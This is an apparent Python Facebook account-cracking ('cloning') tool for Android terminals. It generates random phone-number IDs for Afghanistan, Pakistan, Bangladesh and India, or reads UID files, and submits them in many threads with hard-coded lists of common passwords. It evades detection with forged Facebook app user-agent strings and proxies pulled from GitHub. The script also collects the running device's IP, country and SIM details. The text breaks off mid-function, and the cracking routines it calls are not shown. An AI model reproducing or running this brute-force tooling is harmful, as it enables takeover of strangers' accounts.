#----------------[SaLar-Script-Menu]---------------------------
#facebook : Bilal Ahmed
#update by : SaLar KhAnOo
#Script Owner : Mr SaLar
#whatsapp : ±93707266012
# -*- coding: utf-8 -*-
#----------------------------------------------------------------------------
fbks=('com.facebook.adsmanager','com.facebook.lite','com.facebook.orca','com.facebook.katana')

try:
    import os,requests,json,time,re,random,sys,uuid,string,subprocess
    from string import *
    import bs4
    from concurrent.futures import ThreadPoolExecutor as tred
    from bs4 import BeautifulSoup as sop
    from bs4 import BeautifulSoup
except ModuleNotFoundError: 
    print('\n Installing missing modules ...')
    os.system('pip install requests bs4 futures==2 > /dev/null')
    os.system('python salar.py')
#----------[salar whatsap group box]----------#
print('[•] Join Whatsap Group')
os.system('xdg-open https://chat.whatsapp.com/LbBW5Xq6YVc8xii2CRY0Rx?mode=gi_t')
#----------[salar approval getkey box]----------#
def getKey():

    uuidd = str(os.geteuid()) + str(os.getlogin()) + str(os.getuid())
    id = "".join(uuidd).replace("_","").replace("360","JXB").replace("u","9").replace("a","A")
    plat = platform.version()[14:][:21][::-1].upper()+platform.release()[5:][::-1].upper()+platform.version()[:8]
    xp = plat.replace(' ', '').replace('-', '').replace('#', '').replace(':', '').replace('.', '').replace(')', '').replace('(', '').replace('?', '').replace('=', '').replace('+', '').replace(';', '').replace('*', '').replace('_', '').replace('?', '').replace('  ', '')
    bxd = ""
    bumper = bxd+id+xp
    return bumper 
#------------------[salar mobile hardware Box]-------------------#
import os
import platform
import socket
import requests

def get_prop(prop):
    try:
        return os.popen(f"getprop {prop}").read().strip()
    except:
        return "Unknown"

def get_ip():
    try:
        return requests.get("https://api.ipify.org", timeout=5).text
    except:
        return "Unknown"

def get_country():
    try:
        return requests.get("http://ip-api.com/json/", timeout=5).json().get("country", "Unknown")
    except:
        return "Unknown"

def get_sim_operator():
    try:
        return get_prop("gsm.operator.alpha") or "Unknown"
    except:
        return "Unknown"

def get_network_type():
    try:
        net = get_prop("gsm.network.type")
        return net if net else "Unknown"
    except:
        return "Unknown"

def get_ram():
    try:
        mem = os.popen("grep MemTotal /proc/meminfo").read()
        return mem.split()[1] + " KB"
    except:
        return "Unknown"

def get_storage():
    try:
        stat = os.statvfs('/')
        total = (stat.f_blocks * stat.f_frsize) / (1024**3)
        return f"{round(total,2)} GB"
    except:
        return "Unknown"
# ================== REAL DATA ==================
brand = get_prop("ro.product.brand")
model = get_prop("ro.product.model")
android_version = get_prop("ro.build.version.release")
bit_version = platform.architecture()[0]
ip_address = get_ip()
country = get_country()
internet = "Connected" if socket.create_connection(("8.8.8.8",53),2) is None else "Connected"
sim_operator = get_sim_operator()
network_type = get_network_type()
ram = get_ram()
storage = get_storage()

os.system("clear")
#------------------[salar proxies menu]-------------------#
try:
    prox= requests.get('https://raw.githubusercontent.com/Ramxantanha/data/main/proxies.txt').text
    open('proxies.txt','w').write(proxies)
except Exception as e:
    print('\033[1;37m[•] Loading...')
    
proxies=open('proxies.txt','r').read().splitlines()
#------------------[salar android models menu]-------------------#
android_models=[]
try:
    xx = requests.get('https://raw.githubusercontent.com/Ramxantanha/data/main/strings.txt').text.splitlines()
    for line in xx:
        android_models.append(line)
except:pass
#------------------[salar user agent menu]-------------------#
usr=[]
try:
    xd=requests.get('https://raw.githubusercontent.com/Ramxantanha/data/main/ua.txt').text.splitlines()
    for us in xd:
        usr.append(us)
except: pass
#------------------[salar version menu]-------------------#
import requests

try:
    version = requests.get(
        'https://raw.githubusercontent.com/SaLarKhAnOo2004/SALAR/refs/heads/main/version',
        timeout=5
    ).text.strip()
except:
    version = "1.0.0"  # fallback
#------------------[salar user agent menu]-------------------#
import requests
import random

try:
    data = requests.get('https://raw.githubusercontent.com/SaLarKhAnOo2004/SALAR/refs/heads/main/versions.txt').text.splitlines()
    versions = {}
    for line in data:
        if '|' in line:
            app, ver = line.strip().split('|')
            versions[app] = ver
except:
    versions = {
        "katana": "412.0.0.15.69",
        "lite": "350.1.0.10.112",
        "orca": "247.0.0.30.84",
        "ads": "300.0.0.20.10"
    }

try:
    th = requests.get('https://raw.githubusercontent.com/SaLarKhAnOo2003/Haji/refs/heads/main/threads.txt').text
    max_workers = int(th.strip())
except:
    max_workers = 20

apps = {
    "katana": "FB4A",
    "lite": "FB4A",
    "orca": "Orca-Android",
    "ads": "FBAdsManager"
}

devices = [
    ("Infinix X695", "INFINIX MOBILITY LIMITED", "Infinix", "720", "1440", "2.0"),
    ("SM-G991B", "Samsung", "Samsung", "1080", "2400", "3.0"),
    ("Redmi Note 10", "Xiaomi", "Redmi", "1080", "2400", "2.5"),
    ("TECNO LH7n", "TECNO MOBILE LIMITED", "TECNO", "720", "1600", "2.0")
]

android_versions = ["10", "11", "12", "13"]
carriers = ["Ufone", "Jazz", "Zong", "ATOMA", "Etisalat", "Roshan", "Awcc", "Salaam"]

def generate_ua():
    app_key = random.choice(list(versions.keys()))
    FBAV = versions[app_key]
    FBAN = apps.get(app_key, "FB4A")

    dv, mf, bd, w, h, d = random.choice(devices)
    android = random.choice(android_versions)
    carrier = random.choice(carriers)

    ua = (
        f"[FBAN/{FBAN};"
        f"FBAV/{FBAV};"
        f"FBPN/com.facebook.{app_key if app_key!='katana' else 'katana'};"
        f"FBBV/{random.randint(100000000,499999999)};"
        f"FBLC/en_US;"
        f"FBCA/arm64-v8a;"
        f"FBCR/{carrier};"
        f"FBMF/{mf};"
        f"FBBD/{bd};"
        f"FBDV/{dv};"
        f"FBSV/{android};"
        f"FBDM/{{density={d},width={w},height={h}}};]"
    )

    return ua
#------------------[salar sim menu]-------------------#
sim_id = ''
android_version = subprocess.check_output('getprop ro.build.version.release',shell=True).decode('utf-8').replace('\n','')
model = subprocess.check_output('getprop ro.product.model',shell=True).decode('utf-8').replace('\n','')
build = subprocess.check_output('getprop ro.build.id',shell=True).decode('utf-8').replace('\n','')
fblc = 'en_GB'
try:
        fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')[0].replace('\n','')
except:
        fbcr = 'Zong'
fbmf = subprocess.check_output('getprop ro.product.manufacturer',shell=True).decode('utf-8').replace('\n','')
fbbd = subprocess.check_output('getprop ro.product.brand',shell=True).decode('utf-8').replace('\n','')
fbdv = model
fbsv = android_version
fbca = subprocess.check_output('getprop ro.product.cpu.abilist',shell=True).decode('utf-8').replace(',',':').replace('\n','')
fbdm = '{density=2.0,height='+subprocess.check_output('getprop ro.hwui.text_large_cache_height',shell=True).decode('utf-8').replace('\n','')+',width='+subprocess.check_output('getprop ro.hwui.text_large_cache_width',shell=True).decode('utf-8').replace('\n','')
try:
        fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')
        total = 0
        for i in fbcr:
                total+=1
        select = ('1','2')
        if select == '1':
                fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')[0].replace('\n','')
                sim_id+=fbcr
        elif select == '2':
                try:
                        fbcr = subprocess.check_output('getprop gsm.operator.alpha',shell=True).decode('utf-8').split(',')[1].replace('\n','')
                        sim_id+=fbcr
                except Exception as e:
                        fbcr = "Zong"
                        sim_id+=fbcr
        else:
                fbcr = 'Zong'
                sim_id+=fbcr
except:
        fbcr = "Zong"
device = {
        'android_version':android_version,
        'model':model,
        'build':build,
        'fblc':fblc,
        'fbmf':fbmf,
        'fbbd':fbbd,
        'fbdv':model,
        'fbsv':fbsv,
        'fbca':fbca,
        'fbdm':fbdm}
#------------------[himat command logo menu]-------------------#
logo = f"""\
\033[1;91m
  \033[1;91m__    __  ______  __       __   ______   ________ 
  \033[1;91m/  |  /  |/      |/  \     /  | /      \ /        |
  \033[1;97m$$ |  $$ |$$$$$$/ $$  \   /$$ |/$$$$$$  |$$$$$$$$/ 
  \033[1;97m$$ |__$$ |  $$ |  $$$  \ /$$$ |$$ |__$$ |   $$ |   
  \033[1;97m$$    $$ |  $$ |  $$$$  /$$$$ |$$    $$ |   $$ |   
  \033[1;91m$$$$$$$$ |  $$ |  $$ $$ $$/$$ |$$$$$$$$ |   $$ |   
  \033[1;91m$$ |  $$ | _$$ |_ $$ |$$$/ $$ |$$ |  $$ |   $$ |   
  \033[1;91m$$ |  $$ |/ $$   |$$ | $/  $$ |$$ |  $$ |   $$ |   
  \033[1;91m$$/   $$/ $$$$$$/ $$/      $$/ $$/   $$/    $$/                                                                                                                                                              
\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=
\033[1;37m[•] 𝐀𝐔𝐓𝐇𝐎𝐑   : 𝐃𝐑𝐇𝐈𝐌𝐀𝐓                         
\033[1;37m[•] 𝐅𝐀𝐂𝐄𝐁𝐎𝐎𝐊 : 𝐀𝐡𝐦𝐚𝐝 𝐙𝐢𝐚 𝐇𝐢𝐦𝐚𝐭                          
\033[1;37m[•] 𝐓𝐎𝐎𝐋𝐒    : \033[1;32m𝐅𝐑𝐄𝐄                                 
\033[1;37m[•] 𝐕𝐄𝐑𝐒𝐈𝐎𝐍  :\033[91;1m {version}
\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=
\033[1;37m[•] BRAND           : {brand}
\033[1;37m[•] BIT VERSION     : {bit_version}
\033[1;37m[•] IP ADDRESS      : {ip_address}
\033[1;37m[•] COUNTRY         : {country}
\033[1;37m[•] SIM OPERATOR    : {sim_operator}
\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=
\033[1;37m[•]        \033[1;41m\033[1;37m[𝐖𝐄𝐋𝐋𝐂𝐎𝐌𝐄 𝐓𝐎 \033[1;42m\033[1;37m𝐇𝐈𝐌𝐀𝐓 𝐓𝐎𝐎𝐋𝐒]\x1b[0m               
\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m"""
def linex():
    print('\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m')
#------------------[himat clear menu]-------------------#
def clear():
    os.system('clear')
    print(logo)
#------------------[himat color menu]-------------------#
A = '\x1b[1;97m' 
B = '\x1b[1;96m' 
C = '\x1b[1;91m' 
D = '\x1b[1;92m'
M = '\033[1;31m'
H = '\033[1;32m'
N = '\x1b[1;37m'    
E = '\x1b[1;93m' 
F = '\x1b[1;94m'
G = '\x1b[1;95m'
P = '\033[1;37m'
#------------------[himat apk menu]-------------------#
def cek_apk(session,coki):
    w=session.get("https://mbasic.facebook.com/settings/apps/tabbed/?tab=active",cookies={"cookie":coki}).text
    sop = BeautifulSoup(w,"html.parser")
    x = sop.find("form",method="post")
    game = [i.text for i in x.find_all("h3")]
    if len(game)==0:
        print(f'\r%s [%s•%s] %sActive Apks & Web Not Found %s        '%(N,H,N,H,N))
    else:
        print(f'\r{A} [•]%s Active Apks & Web 👇 '%(H))
        for i in range(len(game)):
            print(f"\r%s [%s] %s %s "%(D,i+1,game[i].replace("Ditambahkan pada"," Ditambahkan pada"),D))
    w=session.get("https://mbasic.facebook.com/settings/apps/tabbed/?tab=inactive",cookies={"cookie":coki}).text
    sop = BeautifulSoup(w,"html.parser")
    x = sop.find("form",method="post")
    game = [i.text for i in x.find_all("h3")]
    if len(game)==0:
        print(f'\r%s [%s•%s] %sExpired Apks & Web Not Found %s        '%(N,M,N,M,N))
    else:
        print(f'\r{A} [•]%s Expired Apks & Web 👇 '%(M))
        for i in range(len(game)):
            print(f"\r%s [%s] %s %s "%(C,i+1,game[i].replace("Kedaluwarsa"," Kedaluwarsa"),A))
#------------------[himat loop menu]-------------------#
loop=0
oks=[]
cps=[]
pcp=[]
id=[]
tokenku=[]       
#------------------[himat main menu]-------------------#
def menu():
            clear()
        #    linex()
            print('[1] File cloning\n[2] Random cloning\n[3] gmail cloning\n[0] Exit menu')
            linex()
            xd=input('Choose an option: ')
            os.system('xdg-open https://www.facebook.com/Ahmad.Zia.Himat.07')
            if xd in ['1','01']:
                clear()
                print(' Put file example:  /sdcard/File.txt  etc..')
                linex()
                file = input(' Put file path\033[1;37m: ')
                try:
                    fo = open(file,'r').read().splitlines()
                except FileNotFoundError:
                    print(' File location not found ')
                    time.sleep(1)
                    menu()
                clear()
                print('\033[1;37m[•] All method working ')
                linex()
                print('[1] Method (\033[1;32mnew\033[1;37m) \033[1;37m[2] Method (\033[1;32mold\033[1;37m)\033[1;37m [3] Method (\033[1;32mmix\033[1;37m)')
                linex()
                mthd=input('Choose: ')
                linex()
                plist = []
                try:
                    ps_limit = int(input('How many passwords do you want to add ? '))
                except:
                    ps_limit =1
                clear()
                print('\033[1;32m exp: first last,firtslast,first123')
                linex()
                for i in range(ps_limit):
                    plist.append(input(f'Put password {i+1}: '))
                clear()
                print('Do you went show cp account? (y/n): ')
                linex()
                cx=input('Choose: ')
                if cx in ['y','Y','yes','Yes','1']:
                    pcp.append('y')
                else:
                    pcp.append('n')
                with tred(max_workers=max_workers) as crack_submit:
                    clear()
                    total_ids = str(len(fo))
                    print('\033[1;37m[•] TOTAL UID : \033[1;32m'+total_ids+f' ')
                    print(f'\033[1;37m[•] SELECTED METHOD :\033[1;32m {mthd}')
                    print(f'\033[1;37m[•] SELECTED PASS LIMIT :\033[1;32m {ps_limit}')
                    print('\033[1;37m[•] AIRPLANE ✈️ MODE [\033[1;91mON\033[1;37m/\033[1;32mOFF\033[1;37m] EVERY 2 MINUTES')
                    linex()
                    for user in fo:
                        ids,names = user.split('|')
                        passlist = plist
                        if mthd in ['1','01']:
                            crack_submit.submit(api1,ids,names,passlist)
                        elif mthd in ['2','02']:
                            crack_submit.submit(api2,ids,names,passlist)
                        elif mthd in ['3','03']:
                            crack_submit.submit(api3,ids,names,passlist)
                print('\033[1;37m')
                linex()
                print('[•] THE PROCESS HAS COMPLETED')
                print('[•] TOTAL OK : \033[1;32m'+str(len(oks)))
                print('\033[1;37m[•] TOTAL CP : \033[91;1m'+str(len(cps)))
                linex()
                input('[•] PRESS ENTER TO BACK ')
                os.system('python salar.py')
            elif xd in ['2','02']:
                clear()
                print('[1] Afghanistan cloning\n[2] Pakistan cloning\n[3] Bangladesh cloning\n[4] India cloning\n[0] Back menu')
                linex()
                x=input(' Choose: ')
                if x in ['1','01']:
                    afg()
                elif x in ['2','02']:
                    pak()
                elif x in ['3','03']:
                    bd()
                elif x in ['4','04']:
                    ind()
            elif xd in ['3','03']:
                gmail()
                exit()
            elif xd in ['4','04']:
                old()
                menu()
            elif xd in ['0','00']:
                exit(' Thanks for use 🥰 ')
            else:
                exit(' Option not found in menu...')
#----------[himat afghanistan cloning menu]----------#
def afg():
        user=[]
        clear()
        print('\033[1;37m[•] code example: 9377,9379,9374,9370')
        linex()
        code = input('\033[1;37m put code: ')
        clear()
        try:
            limit = int(input('\033[1;37m[•] example: 2000, 3000, 5000, 10000\n\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\n\033[1;37mput limit: '))
        except ValueError:
            limit = 5000
        clear()
        print('[1] Method (\033[1;32mnew\033[1;37m) \033[1;37m[2] Method (\033[1;32mold\033[1;37m)\033[1;37m [3] Method (\033[1;32mmix\033[1;37m)')
        linex()
        mthd = input('Choose: ')
        clear()
        print('\033[1;37m[1] Clone with auto pass (\033[1;33monly-afg\033[1;37m) ')
        linex()
        pcs = input('[•] Select: ')
        for nmbr in range(limit):
            nmp = ''.join(random.choice(string.digits) for _ in range(7))
            user.append(nmp)
        with tred(max_workers=max_workers) as salar:    
            clear()
            tl = str(len(user))
            print('\033[1;37m[•] TOTAL UID : \033[1;32m'+tl+f' ')
            print(f'\033[1;37m[•] CHOICE CODE  :\033[1;32m '+code)
            print(f'\033[1;37m[•] SELECTED METHOD :\033[1;32m {mthd}')
            print('\033[1;37m[•] AIRPLANE ✈️ MODE [\033[1;91mON\033[1;37m/\033[1;32mOFF\033[1;37m] EVERY 2 MINUTES')
            linex()
            for psx in user:
                ids = code+psx
                if pcs in ['1','01']:
                    passlist = [psx,ids,'۱۲۳۴۵۶','afghan12345','afghan123','۱۲۳۴۵۶۷۸۹','afghanistan','Afghanistan','500500','100200','10002000','900900','Kabul123','afghan1234','Kabul12345','Afghan100200','Khan123','Afghan12345','Afghan123','۱۲۳۴۵۶۷۸','۱۰۰۲۰۰','۱۰۰۰۲۰۰۰','۵۰۰۵۰۰','kabul123','kabul1234','kabul12345','kabuljan','khankhan','khan12','khanbaba','khan123','khan1234','khan12345','afghani','afghan afghan','afghan100200','Afghan100200','afghan10002000','Afghan10002000','70007000','400500','800900','80009000','afg123','afg1234','afg12345','Afg123','Afg1234','Afg12345','Afg123456','afg123456','khan khan','Khan Khan','Khan khan','افغانستان','کندهاری','اشرف غنی','خاکسار','شایسته','پکتیګا','جلال اباد','ولسمشر','اشرف غنی بابا','ملا برادر','ملا محمد یعقوب مجاهید','مجاهید','کابل جان','کابل کابل','شایسته کندهار','رحمان بابا','مرچ اغا','جنرال عبدالرزیق','سرباز عسکر','ملا مجاهید','بارکزی','کندهاری اغا','د رحمان بابا شعرونه','ګران افغان','د افغانستان اسلامی جمهوریت','د افغانستان اسلامی امارت','ډاکټر نجیب','خاکسار باچا','اغاجان','شیراغا','ارمانی','لیکوال','زده کړیال','ځوان لیکوال','200300','20003000','300400','30004000','400500','0987654321','AFGHAN','123@#$','janjan','KABUL123','KABUL1234','KABUL12345','king123','king1234','king12345','King123','King1234','King12345','786786','king afghan','afghan king','1020304050','@#$%&*-+()','Jan123','Jan12345']
                if mthd in ['1','01']:
                    salar.submit(rand1,ids,passlist)
                if mthd in ['2','02']:
                    salar.submit(rand2,ids,passlist)
                if mthd in ['3','03']:
                    salar.submit(rand3,ids,passlist)
        print('\033[1;37m')
        linex()
        print('[•] THE PROCESS HAS COMPLETED')
        print('[•] TOTAL OK : \033[1;32m'+str(len(oks)))
        print('\033[1;37m[•] TOTAL CP : \033[91;1m'+str(len(cps)))
        linex()
        input('[•] PRESS ENTER TO BACK ')
        os.system('python salar.py')
#----------[himat pakistan cloning menu]----------#
def pak():
        user=[]
        clear()
        print('\033[1;35m Code example: 92301,92303,92306,92302')
        linex()
        code = input('\033[1;37m put code: ')
        clear()
        try:
            limit = int(input('\033[1;37m[•] example: 2000, 3000, 5000, 10000\n\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\n\033[1;37mput limit: '))
        except ValueError:
            limit = 5000
        clear()
        print('[1] Method (\033[1;32mnew\033[1;37m) \033[1;37m[2] Method (\033[1;32mold\033[1;37m)\033[1;37m [3] Method (\033[1;32mmix\033[1;37m)')
        linex()
        mthd = input('Choose: ')
        clear()
        print('\033[1;37m[1] Clone with auto pass (\033[1;33monly-pak\033[1;37m) ')
        linex()
        pcs = input('[•] Select: ')
        for nmbr in range(limit):
            nmp = ''.join(random.choice(string.digits) for _ in range(7))
            user.append(nmp)
        with tred(max_workers=max_workers) as salar:    
            clear()
            tl = str(len(user))
            print('\033[1;37m[•] TOTAL UID : \033[1;32m'+tl+f' ')
            print(f'\033[1;37m[•] CHOICE CODE  :\033[1;32m '+code)
            print(f'\033[1;37m[•] SELECTED METHOD :\033[1;32m {mthd}')
            print('\033[1;37m[•] AIRPLANE ✈️ MODE [\033[1;91mON\033[1;37m/\033[1;32mOFF\033[1;37m] EVERY 2 MINUTES')
            linex()
            for psx in user:
                ids = code+psx
                if pcs in ['1','01']:
                    passlist = [psx,ids,'Pakistan','Khan12345','Khan123','KhanKhan','Khan12@#','123456','500500','100200','10002000','Pashtoon','Pashtoon123','Pashtoon1234','Pashtoon12345','khankhan','khan123','Khanbaba','KhanBaba']
                if mthd in ['1','01']:
                    salar.submit(rand1,ids,passlist)
                if mthd in ['2','02']:
                    salar.submit(rand2,ids,passlist)
                if mthd in ['3','03']:
                    salar.submit(rand3,ids,passlist)
        print('\033[1;37m')
        linex()
        print('[•] THE PROCESS HAS COMPLETED')
        print('[•] TOTAL OK : \033[1;32m'+str(len(oks)))
        print('\033[1;37m[•] TOTAL CP : \033[91;1m'+str(len(cps)))
        linex()
        input('[•] PRESS ENTER TO BACK ')
        os.system('python salar.py')
#----------[himat bangladesh cloning menu]----------#
def bd():
        user=[]
        clear()
        print('\033[1;35m code example: 88016,88017,88018,88019')
        linex()
        code = input('\033[1;37m put code: ')
        clear()
        try:
            limit = int(input('\033[1;37m[•] example: 2000, 3000, 5000, 10000\n\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\n\033[1;37mput limit: '))
        except ValueError:
            limit = 5000
        clear()
        print('[1] Method (\033[1;32mnew\033[1;37m) \033[1;37m[2] Method (\033[1;32mold\033[1;37m)\033[1;37m [3] Method (\033[1;32mmix\033[1;37m)')
        linex()
        mthd = input('Choose: ')
        clear()
        print('\033[1;37m[1] Clone with auto pass (\033[1;33monly-bd\033[1;37m) ')
        linex()
        pcs = input('[•] Select: ')
        for nmbr in range(limit):
            nmp = ''.join(random.choice(string.digits) for _ in range(7))
            user.append(nmp)
        with tred(max_workers=max_workers) as salar:    
            clear()
            tl = str(len(user))
            print('\033[1;37m[•] TOTAL UID : \033[1;32m'+tl+f' ')
            print(f'\033[1;37m[•] CHOICE CODE  :\033[1;32m '+code)
            print(f'\033[1;37m[•] SELECTED METHOD :\033[1;32m {mthd}')
            print('\033[1;37m[•] AIRPLANE ✈️ MODE [\033[1;91mON\033[1;37m/\033[1;32mOFF\033[1;37m] EVERY 2 MINUTES')
            linex()
            for psx in user:
                ids = code+psx
                if pcs in ['1','01']:
                    passlist = [psx,ids,'100200','10002000','bangladesh','bangladesh123','bangladesh1234','bangladesh12345','free fire','Baba123','I love you','KhanBaba']
                if mthd in ['1','01']:
                    salar.submit(rand1,ids,passlist)
                if mthd in ['2','02']:
                    salar.submit(rand2,ids,passlist)
                if mthd in ['3','03']:
                    salar.submit(rand3,ids,passlist)
        print('\033[1;37m')
        linex()
        print('[•] THE PROCESS HAS COMPLETED')
        print('[•] TOTAL OK : \033[1;32m'+str(len(oks)))
        print('\033[1;37m[•] TOTAL CP : \033[91;1m'+str(len(cps)))
        linex()
        input('[•] PRESS ENTER TO BACK ')
        os.system('python salar.py')
#----------[himat india cloning menu]----------#
def ind():
        user=[]
        clear()
        print('\033[1;35m code example: 91778,91930,91902,91712')
        linex()
        code = input('\033[1;37m put code: ')
        clear()
        try:
            limit = int(input('\033[1;37m[•] example: 2000, 3000, 5000, 10000\n\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\033[1;37m=\033[1;91m=\n\033[1;37mput limit: '))
        except ValueError:
            limit = 5000
        clear()
        print('[1] Method (\033[1;32mnew\033[1;37m) \033[1;37m[2] Method (\033[1;32mold\033[1;37m)\033[1;37m [3] Method (\033[1;32mmix\033[1;37m)')
        linex()
        mthd = input('Choose: ')
        clear()
        print('\033[1;37m[1] Clone with auto pass (\033[1;33monly-ind\033[1;37m) ')
        linex()
